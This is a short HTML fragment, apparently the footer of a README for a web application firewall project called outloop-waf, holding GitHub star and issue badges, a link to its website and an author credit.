  <a href="https://github.com/obstinix/outloop-waf/stargazers"><img src="https://img.shields.io/github/stars/obstinix/outloop-waf?style=social" alt="Star on GitHub"></a>
  <a href="https://github.com/obstinix/outloop-waf/issues"><img src="https://img.shields.io/github/issues/obstinix/outloop-waf?color=6366f1" alt="Open issues"></a>
</p>

<p align="center">
  <a href="https://outloop-waf.vercel.app">outloop-waf.vercel.app</a> · Made by <a href="https://github.com/obstinix">obstinix</a>
</p>
